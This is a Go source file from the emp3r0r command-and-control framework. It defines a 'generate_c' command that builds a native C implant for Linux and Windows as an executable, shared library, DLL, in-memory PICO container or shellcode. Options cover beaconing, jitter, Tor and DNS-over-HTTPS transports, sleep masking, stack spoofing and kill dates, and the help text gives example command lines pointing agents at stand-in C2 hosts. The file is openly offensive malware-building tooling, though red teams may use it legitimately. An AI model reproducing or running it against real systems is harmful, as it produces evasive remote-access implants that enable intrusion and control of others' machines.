package operator

import (
	"fmt"
	"strings"

	"github.com/carapace-sh/carapace"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/api/client"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/builder"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/detection"
	"github.com/jm33-m0/emp3r0r/core/internal/def"
	"github.com/jm33-m0/emp3r0r/core/internal/live"
	"github.com/jm33-m0/emp3r0r/core/lib/logging"
	"github.com/jm33-m0/emp3r0r/core/lib/util"
	"github.com/spf13/cobra"
)

// gen_c_cmd is the C agent's own generator. --type is a target type such as
// linux_glibc or windows_gnu, so the OS, libc ABI and toolchain are one
// choice; --arch is the remaining toolchain target.
func gen_c_cmd() *cobra.Command {
	cmd := &cobra.Command{
		Use:     "generate_c",
		GroupID: "agent",
		Short:   "Generate the native C agent",
		Example: "generate_c --type linux_glibc --cc c2.example.com",
		Long: `Generate the native C agent.

--type selects the target type, not the libc: linux_glibc (default),
linux_musl, or windows_gnu. The type chooses the OS, libc ABI and toolchain;
--arch selects the architecture. Linux builds exe, so, or shellcode. Windows
builds a hosted exe, a DLL exporting Run, or a Crystal Palace PICO container
(--format pico) that crystal_kit runs in memory. The DLL and PICO entries block
for the life of the agent, so the loader must call one of them on its own thread.
The PICO links a reusable relinkable agent COFF with the encrypted config and
the selected transport, stack-spoofing, and sleep-mask packages through an
editable Crystal Palace spec (--spec, default PICO spec pico/agent.spec).

The default http_poll channel dials the plain HTTP listener on --cc-http-port when --cc is a bare hostname. The default mbedtls transport handles both plain HTTP (through the shared raw HTTP exchange) and HTTPS (through vendored mbedTLS). On Windows it uses AFD sockets; native WinHTTP is available with --transport winhttp. libssl, libcurl, and tor are Linux runtime-library transports. The default resolver provider is doh (vendored SPCDNS + the mbedTLS HTTPS client); --resolver system selects the OS resolver and a custom resolver provider must exist as core/c_agent/src/resolver/resolver_<name>.c. Unsupported provider names and platform-incompatible options are rejected; --doh with --resolver system and --transport-option with a builtin transport are ignored with a warning.

A custom transport is one --transport choice:
  --transport <name> --transport-option key=value
The provider must exist as core/c_agent/src/transport/transport_<name>.c. Tor is
the reference: --transport tor --transport-option socks5=127.0.0.1:9050.

The shellcode format is marked stager-run so stager_linux can bind its sleep
mask; other formats stay standalone.

Examples:
  generate_c --cc c2.example.com --type linux_glibc --arch amd64
  generate_c --cc c2.example.com --type linux_musl --arch arm64
  generate_c --cc c2.example.com --type windows_gnu --arch amd64
  generate_c --cc c2.example.com --type windows_gnu --arch amd64 --format dll
  generate_c --cc c2.example.com --type windows_gnu --arch amd64 --format pico
  generate_c --cc c2.example.com --type windows_gnu --arch amd64 --format pico --spec ./custom.spec
  generate_c --cc https://front.example.com --type linux_glibc --arch amd64 --transport mbedtls
  generate_c --cc https://c2.example.com:8443 --type linux_glibc --arch amd64 --transport libcurl
  generate_c --cc https://c2.example.com:8443 --type windows_gnu --arch amd64 --transport winhttp
  generate_c --cc c2.example.com --interval 60 --jitter 50
  generate_c --cc abcdef.onion:80 --type linux_glibc --transport tor \
    --transport-option socks5=127.0.0.1:9050`,
		Run: CmdGenerateCAgent,
	}

	cmd.Flags().StringP("type", "t", builder.CAgentTargets[0], fmt.Sprintf("Target type, available: %v", builder.CAgentTargets))
	cmd.Flags().StringP("arch", "a", builder.CAgentArches[0], fmt.Sprintf("Target architecture, available: %v (Windows: amd64, 386, arm64)", builder.CAgentArches))
	cmd.Flags().String("format", builder.CAgentFormats[0], fmt.Sprintf("Output format, available: %v (Windows: exe, dll or pico; Linux: exe, so or shellcode)", builder.CAgentFormats))

	cmd.Flags().String("crypto", builder.CAgentCryptoProviders[0], fmt.Sprintf("Crypto provider, available: %v (Windows: mbedtls)", builder.CAgentCryptoProviders))
	cmd.Flags().String("gzip", builder.CAgentGzipProviders[0], fmt.Sprintf("Compression provider, available: %v", builder.CAgentGzipProviders))
	cmd.Flags().Bool("bof", false, "Include native COFF/BOF loader support (default false on Linux, true on Windows; --bof=true enables opt-in native BOF on Linux)")
	cmd.Flags().String("spec", "", "Custom Crystal Palace PICO spec file (Windows --format pico only; default pico/agent.spec)")

	cmd.Flags().String("glibc-version", builder.CAgentGlibcVersions[0], fmt.Sprintf("Linux oldest glibc ABI to link against, available: %v", builder.CAgentGlibcVersions))
	cmd.Flags().Bool("rvvm", true, "Include the built-in RISC-V interpreter (Linux only, default true; --rvvm=false compiles it out)")

	cmd.Flags().String("cc", defaultC2Address(), "C2 hostname, or an explicit http(s) URL for TLS (Required)")
	cmd.Flags().String("cc-http-port", live.RuntimeConfig.CCHTTPPort, "Port for HTTP polling/beaconing")
	cmd.Flags().String("doh", "", "DNS over HTTPS resolver URL (default https://1.1.1.1/dns-query)")
	cmd.Flags().String("resolver", builder.CAgentResolverProviders[0], fmt.Sprintf("DNS resolver provider or custom resolver name, available: %v (default doh)", builder.CAgentResolverProviders))
	cmd.Flags().String("transport", builder.CAgentTransportProviders[0], fmt.Sprintf("Transport provider or custom transport name, available: %v (default mbedtls)", builder.CAgentTransportProviders))
	cmd.Flags().StringSlice("transport-option", nil, "Custom transport option as key=value (repeatable)")

	cmd.Flags().Int("interval", 60, "C2 beacon interval in seconds")
	cmd.Flags().Int("jitter", 50, "Beacon jitter percentage (0-100); sleeps in [interval*(1-jitter%), interval]")
	cmd.Flags().Int("poll-window", 5, "Seconds to wait for commands after hello before entering masked sleep")
	cmd.Flags().Int("offline-grace", 0, "Seconds a sleeping agent stays listed before removal (0 derives from interval and poll window)")
	cmd.Flags().String("kill-date", "", "Self-destruct date (RFC3339, YYYY-MM-DD, Unix seconds, or 'none'); default 60 days from build")

	addFlagToGroup(cmd, "Target Options", "type", "arch", "format")
	addFlagToGroup(cmd, "Build Options", "crypto", "gzip", "bof", "spec")
	addFlagToGroup(cmd, "Linux Options", "glibc-version", "rvvm")
	addFlagToGroup(cmd, "C2 Options", "cc", "cc-http-port", "doh", "resolver", "transport", "transport-option")
	addFlagToGroup(cmd, "Beaconing Options", "interval", "jitter", "poll-window", "offline-grace", "kill-date")
	markFlagPlatform(cmd, "linux", "rvvm")
	markFlagTargetTypes(cmd, []string{"linux_glibc"}, "glibc-version")
	groupedFlagHelp(cmd, []string{
		"Target Options",
		"Build Options",
		"Linux Options",
		"C2 Options",
		"Beaconing Options",
	})

	cmd.MarkFlagRequired("cc")

	carapace.Gen(cmd).FlagCompletion(carapace.ActionMap{
		"type":          carapace.ActionValues(builder.CAgentTargets...),
		"arch":          carapace.ActionValues(builder.CAgentArches...),
		"format":        carapace.ActionValues(builder.CAgentFormats...),
		"crypto":        carapace.ActionValues(builder.CAgentCryptoProviders...),
		"gzip":          carapace.ActionValues(builder.CAgentGzipProviders...),
		"glibc-version": carapace.ActionValues(builder.CAgentGlibcVersions...),
		"cc":            carapace.ActionValues(c2AddressCompletions()...),
		"cc-http-port":  carapace.ActionValues(c2PortCompletions()...),
		"doh":           carapace.ActionValues("https://1.1.1.1/dns-query", "https://8.8.8.8/dns-query", "https://9.9.9.9/dns-query"),
		"resolver":      carapace.ActionValues(builder.CAgentResolverProviders...),
		"transport":     carapace.ActionValues(builder.CAgentTransportProviders...),
		"spec":          carapace.ActionFiles(),
		"interval":      carapace.ActionValues("30", "60", "120", "300"),
		"jitter":        carapace.ActionValues("0", "20", "50"),
		"poll-window":   carapace.ActionValues("1", "5", "10", "30"),
		"offline-grace": carapace.ActionValues("0", "120", "300", "600"),
		"kill-date":     carapace.ActionValues("none"),
	})
	return cmd
}

// CmdGenerateCAgent builds the native C agent. --type is the target type
// (OS, libc ABI and toolchain); --arch is the remaining toolchain target.
func CmdGenerateCAgent(cmd *cobra.Command, _ []string) {
	platform, libc, err := builder.ParseCAgentTarget(flagString(cmd, "type"))
	if err != nil {
		logging.Errorf("%v", err)
		return
	}
	crypto := flagString(cmd, "crypto")
	format := flagString(cmd, "format")
	arch := flagString(cmd, "arch")
	glibcVersion := flagString(cmd, "glibc-version")
	bof := flagBool(cmd, "bof")
	rvvm := flagBool(cmd, "rvvm")
	dynload := builder.CAgentDynloadForLibc(libc, builder.CAgentDynloadModes[0], false)
	if platform == "windows" {
		// The target type fixes the libc and toolchain. Only an explicit
		// Linux-only flag overrides the Windows defaults, and validation then
		// rejects it.
		if !cmd.Flags().Changed("glibc-version") {
			glibcVersion = ""
		}
		if !cmd.Flags().Changed("crypto") {
			crypto = "mbedtls"
		}
		if !cmd.Flags().Changed("format") {
			format = "exe"
		}
		if !cmd.Flags().Changed("arch") {
			arch = "amd64"
		}
		if !cmd.Flags().Changed("bof") {
			bof = true
		}
		if !cmd.Flags().Changed("rvvm") {
			rvvm = false
		}
		dynload = ""
	}
	channelMode := def.C2ChannelModeDefault
	transportName := flagString(cmd, "transport")
	transportSet := cmd.Flags().Changed("transport")
	if transportSet && transportName != "" && !builder.IsBuiltinCAgentTransport(transportName) {
		channelMode = transportName
	}
	transportOptions, err := parseTransportOptions(cmd)
	if err != nil {
		logging.Errorf("Invalid transport option: %v", err)
		return
	}
	provider, err := builder.ResolveCAgentTransport(channelMode, transportName, transportSet)
	if err != nil {
		logging.Errorf("Invalid transport: %v", err)
		return
	}
	interval, _ := cmd.Flags().GetInt("interval")
	jitter, _ := cmd.Flags().GetInt("jitter")
	pollWindow, _ := cmd.Flags().GetInt("poll-window")
	offlineGrace, _ := cmd.Flags().GetInt("offline-grace")
	if pollWindow < 1 {
		logging.Errorf("Invalid poll window: must be >= 1 second")
		return
	}
	if offlineGrace < 0 {
		logging.Errorf("Invalid offline grace: must be >= 0 seconds")
		return
	}
	if err := builder.ValidateCAgentPollTiming(interval, jitter); err != nil {
		logging.Errorf("Invalid beacon timing: %v", err)
		return
	}
	killDate, err := parseKillDateFlag(cmd)
	if err != nil {
		logging.Errorf("%v", err)
		return
	}
	requestedShellcode := format == "shellcode"
	providers := builder.CAgentProviders{
		Platform:  platform,
		Crypto:    crypto,
		Gzip:      flagString(cmd, "gzip"),
		Transport: provider,
		Resolver:  flagString(cmd, "resolver"),
		Dynload:   dynload,
		Glibc:     glibcVersion,
		Libc:      libc,
		Arch:      arch,
		Format:    format,
		Bof:       builder.BoolProvider(bof),
		Rvvm:      builder.BoolProvider(rvvm),
		Spec:      flagString(cmd, "spec"),
	}
	opts := builder.AgentConfig{
		CCAddress:            getStringOptPtr(cmd, "cc"),
		CCHTTPPort:           getStringOptPtr(cmd, "cc-http-port"),
		DoHServer:            getStringOptPtr(cmd, "doh"),
		C2ChannelMode:        &channelMode,
		AllowCustomTransport: true,
		TransportOptions:     transportOptions,
		PollInterval:         &interval,
		PollWindow:           &pollWindow,
		OfflineGrace:         &offlineGrace,
		Jitter:               &jitter,
		KillDate:             killDate,
		// shellcode is the artifact stager_linux embeds for a local payload.
		// Mark it so the agent binds the stager mask and identity FDs.
		IsStager: requestedShellcode,
	}
	if err := builder.ValidateCAgentProviders(providers); err != nil {
		logging.Errorf("Invalid C agent providers: %v", err)
		return
	}
	if providers.Format == "shellcode" {
		providers.Format = "so"
	}

	logging.Infof("Generating C agent in the background; output follows")
	go func() {
		generationMu.Lock()
		defer generationMu.Unlock()

		plan := builder.PlanCAgent(opts, providers, channelMode)
		providers.Transport = plan.Transport
		providers.Resolver = plan.Resolver
		for _, warning := range plan.Warnings {
			logging.Warningf("%s", warning)
		}

		res, err := builder.GenerateCAgentWorkflow(opts, providers, client.SignAgent)
		if err != nil {
			logging.Errorf("Failed to generate C agent: %v", err)
			return
		}
		plan = builder.PlanCAgent(opts, providers, channelMode)

		if requestedShellcode {
			logging.Successf("Generated C agent shared object: %s (%d bytes)", res.OutputFile, util.FileSize(res.OutputFile))
		} else {
			logging.Successf("Generated C agent: %s (%d bytes)", res.OutputFile, util.FileSize(res.OutputFile))
		}
		if requestedShellcode {
			pic, wrapErr := wrapCAgentWithMalasada(res.OutputFile)
			if wrapErr != nil {
				logging.Errorf("Malasada producer: %v", wrapErr)
			} else {
				logging.Successf("Generated malasada PIC: %s (%d bytes)", pic, util.FileSize(pic))
			}
		}
		logging.Infof("C agent UUID: %s", util.AgentRef(res.AgentUUID))
		logging.Infof("Config payload: %d bytes, encrypted with the C2 MagicString", res.ConfigSize)
		logging.Infof("C agent transport: channel=%s transport=%s resolver=%s endpoint=%s",
			channelMode, plan.Transport, plan.Resolver, plan.Endpoint)
	}()
}

func flagString(cmd *cobra.Command, name string) string {
	v, _ := cmd.Flags().GetString(name)
	return v
}

func flagBool(cmd *cobra.Command, name string) bool {
	v, _ := cmd.Flags().GetBool(name)
	return v
}

// wrapCAgentWithMalasada runs the installed malasada producer on a C agent
// shared object. The builder owns the agent; the producer owns the PIC wrapper.
func wrapCAgentWithMalasada(soPath string) (string, error) {
	producer, dir := detection.SoleProducer("linux")
	if dir == "" {
		return "", fmt.Errorf("no Linux shellcode producer is installed")
	}
	output := strings.TrimSuffix(soPath, ".so") + ".bin"
	artifact, buildLog, err := detection.WrapWithProducer(
		map[string]string{producer: dir}, producer, soPath, output, nil)
	if err != nil {
		return "", fmt.Errorf("%s build: %w\n%s", producer, err, lastLogLines(buildLog, 20))
	}
	return artifact, nil
}
